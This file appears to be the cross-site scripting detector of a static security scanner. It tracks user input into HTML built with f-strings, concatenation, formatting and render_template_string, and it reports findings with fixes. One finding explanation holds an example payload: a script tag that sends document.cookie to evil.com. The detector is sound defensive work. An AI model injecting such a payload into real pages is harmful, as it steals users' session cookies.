"""XSS detection via AST analysis."""
import ast
import re
from html.parser import HTMLParser
from typing import Dict, List, Optional, Set
from .base import (
    BaseAnalyzer,
    TaintTracker,
    _ParsedSource,
    _SINK_XSS,
    _TAG_ASSIGN,
    _TAG_ANNASSIGN,
    _TAG_AUGASSIGN,
    _TAG_BINOP,
    _TAG_CALL,
    _TAG_JOINEDSTR,
    extract_call_arg,
    extract_const_str,
    extract_var_name,
    find_tainted_binop_child,
    reconstruct_binop_string,
)
from ..models.finding import Finding, Severity, VulnerabilityType

HTML_TAG_PATTERN = re.compile(r"<[a-zA-Z][^>]*>")
_RTS_KW_ARGS = frozenset(("source", "template_string", "template"))


class _TextContext(HTMLParser):
    """Only accept markers demonstrably inside ordinary HTML text."""
    def __init__(self, marker):
        super().__init__(convert_charrefs=False)
        self.marker = marker
        self.raw = []
        self.count = 0

    def handle_starttag(self, tag, attrs):
        if tag in ("script", "style", "textarea", "title", "svg", "math", "iframe", "noscript", "xmp", "plaintext"):
            self.raw.append(tag)

    def handle_endtag(self, tag):
        if self.raw and self.raw[-1] == tag:
            self.raw.pop()

    def handle_data(self, data):
        if not self.raw:
            self.count += data.count(self.marker)


def _ordinary_text(parts):
    marker = "WV_CONTEXT_HOLE_7E1"
    if any(marker in part for part in parts):
        return False
    parser = _TextContext(marker)
    try:
        parser.feed(marker.join(parts))
        parser.close()
    except (ValueError, AssertionError):
        return False
    return parser.count == len(parts) - 1 and parser.count > 0


def _fstring_text_only(node):
    parts = [""]
    for value in node.values:
        if isinstance(value, ast.Constant) and isinstance(value.value, str):
            parts[-1] += value.value
        elif isinstance(value, ast.FormattedValue):
            parts.append("")
        else:
            return False
    return _ordinary_text(parts)


def _make_finding(endpoint: str, file_path: str, line: int, code: str, variable: str, context: str) -> Finding:
    return Finding(
        vuln_type=VulnerabilityType.XSS,
        severity=Severity.CRITICAL,
        endpoint=endpoint,
        file=file_path,
        line=line,
        code_snippet=code,
        explanation=(
            f"Variable '{variable}' appears to contain user input that is "
            f"included in HTML output without escaping ({context}). "
            f"An attacker can inject '<script>document.location="
            f"\"http://evil.com/?c=\"+document.cookie</script>' to steal cookies."
        ),
        fix_recommendation="Use context-specific output encoding and validated URL schemes; avoid inserting untrusted data into script, style, or template source.",
        rule_id="WV-XSS-HTML-CONSTRUCTION",
        fix_before=f'return f"<h1>{{{variable}}}</h1>"',
        fix_after=f'from markupsafe import escape\nreturn f"<h1>{{escape({variable})}}</h1>"',
        reference="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
        source="SAST",
        cwe="CWE-79",
        subtype="server-html-construction",
    )


def _is_render_template_string(node: ast.Call) -> bool:
    fn = node.func
    ft = type(fn)
    if ft is ast.Name:
        return fn.id == "render_template_string"
    if ft is ast.Attribute:
        return fn.attr == "render_template_string"
    return False


def analyze_parsed(
    parsed: _ParsedSource,
    endpoint: str,
    file_path: str,
    findings: List[Finding],
    assign_taint: Optional[Dict[int, bool]] = None,
) -> None:
    """Run XSS detection against pre-extracted AST events."""
    if not (parsed.sink_mask & _SINK_XSS):
        return

    tracker = TaintTracker(parsed, assign_taint, safe_calls=frozenset(('int', 'float', 'escape', 'html_escape', 'html.escape', 'markupsafe.escape', 'django.utils.html.escape')))
    strict_tracker = TaintTracker(parsed, safe_calls=frozenset(('int', 'float')))
    html_vars: Set[str] = set()
    events = parsed.events
    n = len(events)
    i = 0
    while i < n:
        tag, node, end_idx, extra = events[i]
        strict_tracker.handle_event(i, tag, node, extra)
        if tag == _TAG_ASSIGN or tag == _TAG_ANNASSIGN:
            val = node.value
            const_val = extract_const_str(val, "")
            targets = node.targets if tag == _TAG_ASSIGN else (node.target,)
            for t in targets:
                vname = extract_var_name(t)
                if vname:
                    if const_val is not None and HTML_TAG_PATTERN.search(const_val):
                        html_vars.add(vname)
                    elif const_val is not None:
                        html_vars.discard(vname)
            tracker.handle_event(i, tag, node, extra)
        elif tag == _TAG_AUGASSIGN:
            if type(node.op) is ast.Add:
                target_name = extract_var_name(node.target)
                if target_name in html_vars and strict_tracker.is_tainted(node.value) and type(node.value) is not ast.BinOp:
                    var_name = extract_var_name(node.value) or "input"
                    findings.append(_make_finding(
                        endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                        var_name, "augmented concatenation with HTML tags"
                    ))
            tracker.handle_event(i, tag, node, extra)
        elif tracker.handle_event(i, tag, node, extra):
            pass
        elif tag == _TAG_JOINEDSTR:
            const_parts: List[str] = []
            for value in node.values:
                if type(value) is ast.Constant and isinstance(value.value, str):
                    const_parts.append(value.value)
            if const_parts and HTML_TAG_PATTERN.search(
                const_parts[0] if len(const_parts) == 1 else "".join(const_parts)
            ):
                active_tracker = tracker if _fstring_text_only(node) else strict_tracker
                has_taint = False
                culprit_var = ""
                for value in node.values:
                    if type(value) is ast.FormattedValue:
                        var_name = extract_var_name(value.value)
                        if active_tracker.is_tainted(value.value) or (
                            var_name and active_tracker.is_name_tainted(var_name)
                        ):
                            has_taint = True
                            culprit_var = var_name or culprit_var
                if has_taint:
                    findings.append(_make_finding(
                        endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                        culprit_var or "input", "f-string with HTML tags"
                    ))
        elif tag == _TAG_BINOP:
            op_t = type(node.op)
            if op_t is ast.Add:
                full_string = reconstruct_binop_string(node, "")
                if HTML_TAG_PATTERN.search(full_string):
                    active_args = strict_tracker.active_func_args
                    tainted_node = find_tainted_binop_child(
                        parsed, node, strict_tracker.tainted_vars, strict_tracker.safe_vars, active_args, strict_tracker.safe_calls
                    )
                    if tainted_node is not None:
                        var_name = extract_var_name(tainted_node) or "input"
                        findings.append(_make_finding(
                            endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                            var_name, "concatenation with HTML tags"
                        ))
                        i = end_idx
                        continue
            elif op_t is ast.Mod:
                left_str = extract_const_str(node.left, "")
                if left_str is not None and HTML_TAG_PATTERN.search(left_str) and strict_tracker.is_tainted(node.right):
                    var_name = extract_var_name(node.right) or "input"
                    findings.append(_make_finding(
                        endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                        var_name, "% formatting with HTML tags"
                    ))
                    i = end_idx
                    continue
        elif tag == _TAG_CALL:
            fn = node.func
            if type(fn) is ast.Attribute and fn.attr == "format":
                fmt_str = extract_const_str(fn.value, "")
                if fmt_str is not None and HTML_TAG_PATTERN.search(fmt_str):
                    flagged = False
                    for arg in node.args:
                        if strict_tracker.is_tainted(arg):
                            var_name = extract_var_name(arg) or "input"
                            findings.append(_make_finding(
                                endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                                var_name, "str.format() with HTML tags"
                            ))
                            flagged = True
                            break
                    if flagged:
                        i = end_idx
                        continue
                    for kw in node.keywords:
                        if strict_tracker.is_tainted(kw.value):
                            var_name = kw.arg or "input"
                            findings.append(_make_finding(
                                endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                                var_name, "str.format() with HTML tags"
                            ))
                            flagged = True
                            break
                    if flagged:
                        i = end_idx
                        continue
            if _is_render_template_string(node):
                arg = extract_call_arg(node, _RTS_KW_ARGS)
                if arg is not None:
                    flagged_rts = False
                    if strict_tracker.is_tainted(arg):
                        var_name = extract_var_name(arg) or "input"
                        findings.append(_make_finding(
                            endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                            var_name, "render_template_string with user input"
                        ))
                        flagged_rts = True
                    elif type(arg) is ast.Name and strict_tracker.is_name_tainted(arg.id):
                        findings.append(_make_finding(
                            endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                            arg.id, "render_template_string with user input variable"
                        ))
                        flagged_rts = True
                    elif type(arg) is ast.JoinedStr:
                        for value in arg.values:
                            if type(value) is ast.FormattedValue:
                                var_name = extract_var_name(value.value)
                                if var_name and strict_tracker.is_name_tainted(var_name):
                                    findings.append(_make_finding(
                                        endpoint, file_path, node.lineno, parsed.get_line_text(node.lineno),
                                        var_name, "render_template_string with user input in f-string"
                                    ))
                                    flagged_rts = True
                    if flagged_rts:
                        i = end_idx
                        continue
        i += 1


class XSSAnalyzer(BaseAnalyzer):
    """Detects Cross-Site Scripting risks in view function source code.

    Looks for:
    - f-strings containing HTML tags with user-input variables
    - render_template_string() calls with user-controlled input
    """

    def analyze(self) -> List[Finding]:
        analyze_parsed(self._parsed, self.endpoint, self.file_path, self.findings)
        return self.findings

    def _flag(self, line: int, code: str, variable: str, context: str) -> None:
        self.findings.append(_make_finding(self.endpoint, self.file_path, line, code, variable, context))
